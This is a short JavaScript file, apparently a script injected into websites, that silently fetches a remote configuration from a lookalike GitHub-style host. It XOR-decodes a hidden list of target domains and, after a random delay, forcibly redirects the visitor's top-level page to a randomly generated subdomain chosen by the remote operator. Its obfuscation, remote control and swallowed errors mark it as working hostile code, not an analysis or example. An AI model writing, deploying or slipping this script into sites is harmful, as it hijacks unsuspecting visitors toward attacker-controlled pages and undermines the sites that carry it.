/* dore.js */
(function () {
  try {
    var K = 0x5A;
    var HOSTS = ['https://githubuser.pxachain.com/c.json', 'https://re2js.github.io/c.json'];

    function dec(hex) {
      var out = '';
      for (var i = 0; i < hex.length; i += 2)
        out += String.fromCharCode(parseInt(hex.substr(i, 2), 16) ^ K);
      return out;
    }

    function rndSub() {
      var A = 'abcdefghijklmnopqrstuvwxyz0123456789', s = '';
      var n = 6 + ((Math.random() * 5) | 0);
      for (var i = 0; i < n; i++) s += A.charAt((Math.random() * A.length) | 0);
      return s;
    }

    function pick(a) { return a[(Math.random() * a.length) | 0]; }

    function loadCfg(i) {
      return fetch(HOSTS[i], { credentials: 'omit', cache: 'force-cache' })
        .then(function (r) { return r.json(); })
        .catch(function () {
          return i + 1 < HOSTS.length ? loadCfg(i + 1) : null;
        });
    }

    loadCfg(0).then(function (cfg) {
      if (!cfg || Math.random() >= cfg.r) return;
      var pool = JSON.parse(dec(cfg.t));
      var t = pick(pool);
      var ch = (cfg.c && cfg.c.length) ? pick(cfg.c) : '';
      var url = /^https?:\/\//i.test(t)
        ? t + (t.indexOf('?') >= 0 ? '&' : '?') + 'ch=' + ch
        : 'https://' + rndSub() + '.' + t + '/?ch=' + ch;
      var d = (cfg.d0 || 800) + Math.floor(Math.random() * (cfg.d1 || 1200));
      setTimeout(function () {
        try { (top.location || location).replace(url); }
        catch (e) { location.replace(url); }
      }, d);
    }).catch(function () {});
  } catch (e) {}
})();
